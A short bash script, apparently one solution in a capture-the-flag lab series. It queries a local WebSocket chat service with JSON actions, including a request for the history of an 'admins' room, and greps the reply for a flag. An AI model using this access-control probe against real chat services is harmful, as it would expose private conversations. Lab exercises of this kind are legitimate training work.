#!/usr/bin/env bash
# 36 WebSocket from a Kali terminal: websocat is the usual client (`websocat ws://host/chat`); here the
# `websockets` package's CLI client (python3 -m websockets) does the same: one JSON message per line.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
W=ws://127.0.0.1:5006/chat
{ echo '{"action":"help"}'; echo '{"action":"history","room":"general"}'; echo '{"action":"history","room":"admins"}'; sleep 2; } \
  | timeout 6 python3 -m websockets $W 2>/dev/null | sed 's/^< //' | tee /tmp/wk/w36 || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w36 | head -1)"
